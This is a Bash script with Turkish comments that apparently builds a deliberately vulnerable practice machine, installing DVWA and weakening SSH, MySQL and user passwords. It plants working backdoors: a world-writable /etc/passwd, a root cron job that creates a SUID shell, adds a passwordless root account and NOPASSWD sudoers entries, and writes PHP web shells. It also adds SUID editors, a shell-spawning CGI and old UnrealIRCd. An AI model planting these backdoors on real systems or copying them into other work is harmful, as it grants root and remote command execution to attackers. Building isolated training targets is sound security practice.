#!/bin/bash
set -e

# =============================================================================
# REAPER + DVWA + EKSTRA ZAFİYETLER (passwd writable, cron backdoor, SUID, vs)
# Kullanım: sudo ./weakbox.sh --vuln | --fix
# =============================================================================

sleep 2
echo "===================================================================="
echo " UYARI: BU SCRİPT AŞIRI ZAYIF BİR SİSTEM YARATIR!"
echo " - /etc/passwd yazılabilir"
echo " - Her 5 dakikada root shell bırakan cron"
echo " - SUID + sudoers + web shell upload"
echo " - Sadece izole VM'de kullanın!"
echo "===================================================================="
read -p "Devam etmek için 'I UNDERSTAND AND ACCEPT THE RISK' yazın: " USER_ACK
[[ "$USER_ACK" == "I UNDERSTAND AND ACCEPT THE RISK" ]] || { echo "İptal edildi."; exit 1; }
clear


echo -e "\033[1;31m"
cat << "EOF"
   _____      _         _       
  / ____|    (_)       | |      
 | |  __ _ __ _ _______| |_   _ 
 | | |_ | '__| |_  /_  / | | | |
 | |__| | |  | |/ / / /| | |_| |
  \_____|_|  |_/___/___|_|\__, |
                           __/ |
                          |___/ 
                                            
               + DVWA + PASSWD WRITABLE + CRON BACKDOOR
EOF
echo -e "\033[0m"

# Dağıtım tespiti 
if [ -f /etc/os-release ]; then . /etc/os-release; DISTRO=$ID
elif [ -f /etc/arch-release ]; then DISTRO="arch"
elif [ -f /etc/redhat-release ]; then DISTRO=$(grep -q "CentOS" /etc/redhat-release && echo "centos" || echo "rhel")
else echo "Desteklenmeyen dağıtım"; exit 1; fi
echo "[+] Dağıtım: $DISTRO"

# Paket yöneticileri
install_apt() { sudo apt update -y && sudo apt install -y build-essential git curl wget unzip nmap net-tools openssh-server vsftpd apache2 mysql-server samba php libapache2-mod-php php-mysql php-gd php-xml proftpd-basic proftpd-mod-copy telnetd openbsd-inetd distcc exploitdb nikto wireshark python3-pip; }
install_dnf() { sudo dnf install -y git curl wget nmap net-tools openssh-server vsftpd httpd mariadb-server samba php php-mysqlnd php-gd php-xml proftpd telnet-server xinetd distcc exploitdb nikto wireshark; }
install_yum() { sudo yum groupinstall -y "Development Tools" && sudo yum install -y git curl wget nmap net-tools openssh-server vsftpd httpd mariadb-server samba php php-mysqlnd php-gd php-xml proftpd telnet-server xinetd distcc exploitdb nikto wireshark; }
install_pacman() { sudo pacman -Sy --noconfirm base-devel git curl wget nmap net-tools openssh vsftpd apache mariadb samba php php-gd php-mysql proftpd telnet xinetd distcc exploitdb nikto wireshark; }

# ========== ZAYIFLAMA FONKSİYONLARI ==========
setup_ssh_weak() { sudo sed -i 's/#PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config; sudo sed -i 's/PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config; echo 'root:passw0rd' | sudo chpasswd; sudo systemctl enable ssh --now || sudo systemctl enable sshd --now; }

add_weak_users() { sudo useradd -m -s /bin/bash bob 2>/dev/null || true; echo 'bob:password' | sudo chpasswd; sudo useradd -m -s /bin/bash john 2>/dev/null || true; echo 'john:letmein' | sudo chpasswd; }

start_services() { case "$DISTRO" in ubuntu|debian) sudo systemctl enable --now vsftpd apache2 mysql smbd openbsd-inetd ;; *) sudo systemctl enable --now vsftpd httpd mariadb smb xinetd ;; esac; }

setup_mysql_weak() { sudo systemctl start mysql 2>/dev/null || sudo systemctl start mariadb; mysql -e "ALTER USER 'root'@'localhost' IDENTIFIED BY '';" 2>/dev/null || true; }

# /etc/passwd yazılabilir olsun
make_passwd_writable() {
    echo "[+] /etc/passwd normal kullanıcı tarafından YAZILABİLİR yapılıyor..."
    sudo chmod 666 /etc/passwd
    echo "[!] Artık 'bob' veya 'john' ile: echo 'hacker::0:0::/root:/bin/bash' >> /etc/passwd → root!"
}

# Her 5 dakikada root shell bırakan cron
install_cron_backdoor() {
    echo "[+] Her 5 dakikada bir root yetkisiyle çalışan backdoor cron ekleniyor..."
    BACKDOOR_SCRIPT="/tmp/.evil.sh"
    CRON_JOB="*/5 * * * * root bash $BACKDOOR_SCRIPT"

    cat << 'EOF' | sudo tee $BACKDOOR_SCRIPT > /dev/null
#!/bin/bash
# Root shell bırak
cp /bin/bash /tmp/sh
chmod u+s /tmp/sh
echo "[+] /tmp/sh → SUID root shell!"

# john'a sudo yetkisi ver
echo 'john ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers

# /etc/passwd'ya yeni root kullanıcı ekle
if ! grep -q "^hacker:" /etc/passwd; then
    echo 'hacker::0:0:Hacker:/root:/bin/bash' >> /etc/passwd
fi

# Web shell upload izni
chmod 777 /var/www/html
echo '<?php system($_GET["cmd"]); ?>' > /var/www/html/shell.php
EOF
    sudo chmod +x $BACKDOOR_SCRIPT

    # Cron job ekle
    (sudo crontab -l 2>/dev/null | grep -v "$BACKDOOR_SCRIPT"; echo "$CRON_JOB") | sudo crontab -
    echo "[+] Cron job eklendi: her 5 dakikada /tmp/sh ve shell.php güncellenir"
}

# SUID zafiyetleri
add_suid_bins() {
    echo "[+] SUID root: find, vim, less..."
    sudo chmod u+s /usr/bin/find /usr/bin/vim /usr/bin/less 2>/dev/null || true
}

# sudoers zafiyeti
add_sudo_nopasswd() {
    echo "[+] bob'a NOPASSWD sudo yetkisi..."
    echo 'bob ALL=(ALL) NOPASSWD: ALL' | sudo tee -a /etc/sudoers > /dev/null
}

# Web shell upload klasörü
enable_web_upload() {
    echo "[+] /var/www/html 777 → web shell upload!"
    sudo chmod 777 /var/www/html
    echo '<?php system($_GET["cmd"]); ?>' | sudo tee /var/www/html/backdoor.php > /dev/null
}

# DVWA 
install_dvwa() {
    sudo rm -rf /var/www/html/dvwa
    sudo git clone https://github.com/digininja/DVWA.git /var/www/html/dvwa
    sudo cp /var/www/html/dvwa/config/config.inc.php.dist /var/www/html/dvwa/config/config.inc.php
    sudo sed -i "s/p@ssw0rd//" /var/www/html/dvwa/config/config.inc.php
    sudo chown -R www-data:www-data /var/www/html/dvwa 2>/dev/null || sudo chown -R apache:apache /var/www/html/dvwa
    mysql -e "CREATE DATABASE IF NOT EXISTS dvwa; CREATE USER 'dvwa'@'localhost' IDENTIFIED BY ''; GRANT ALL ON dvwa.* TO 'dvwa'@'localhost';"
}

# CGI, ProFTPD, UnrealIRCD, DistCC 
setup_cgi_vuln() { DIR="/usr/lib/cgi-bin"; [[ "$DISTRO" =~ ^(fedora|centos|rhel|rocky|arch)$ ]] && DIR="/var/www/cgi-bin" && sudo mkdir -p $DIR; echo '#!/bin/bash\necho "Content-type: text/html"\necho ""\n/bin/sh' | sudo tee $DIR/cmd.cgi; sudo chmod +x $DIR/cmd.cgi; }
setup_proftpd_vuln() { echo '<IfModule mod_copy.c> SITE_CPTO enable </IfModule>' | sudo tee /etc/proftpd/conf.d/copy.conf 2>/dev/null || sudo tee -a /etc/proftpd.conf; sudo systemctl restart proftpd; }
setup_unrealircd() { cd /tmp; wget -q https://www.unrealircd.org/downloads/Unreal3.2.8.1.tar.gz && tar xzf Unreal3.2.8.1.tar.gz && cd Unreal3.2.8.1 && ./Config -quick > /dev/null && make -s && sudo make install && sudo /usr/local/bin/unreal start; }
setup_distccd() { sudo systemctl enable --now distcc; }

# ========== GÜVENLİ HALE GETİR ==========
restore_secure() {
    echo "[+] Sistem temizleniyor..."
    sudo chmod 644 /etc/passwd
    sudo rm -f /tmp/.evil.sh /tmp/sh /var/www/html/*.php /usr/lib/cgi-bin/cmd.cgi
    sudo crontab -r
    sudo sed -i '/bob ALL/d' /etc/sudoers
    sudo sed -i '/john ALL/d' /etc/sudoers
    sudo chmod og-w /var/www/html
    sudo chmod u-s /usr/bin/find /usr/bin/vim /usr/bin/less 2>/dev/null || true
    sudo systemctl disable --now proftpd distccd vsftpd apache2 httpd mysql mariadb smb xinetd 2>/dev/null || true
    echo "[+] Sistem güvenli hale getirildi."
}

# ========== ANA AKIS ==========
if [ "$1" == "--vuln" ]; then
    case "$DISTRO" in ubuntu|debian) install_apt ;; fedora) install_dnf ;; centos|rhel|rocky) install_yum ;; arch) install_pacman ;; *) echo "Desteklenmiyor"; exit 1 ;; esac

    setup_ssh_weak
    add_weak_users
    start_services
    setup_mysql_weak
    install_dvwa
    setup_cgi_vuln
    setup_proftpd_vuln
    setup_unrealircd || true
    setup_distccd

    make_passwd_writable
    install_cron_backdoor
    add_suid_bins
    add_sudo_nopasswd
    enable_web_upload



elif [ "$1" == "--fix" ]; then
    restore_secure
else
    echo "Kullanım: $0 --vuln | --fix"
    exit 1
fi
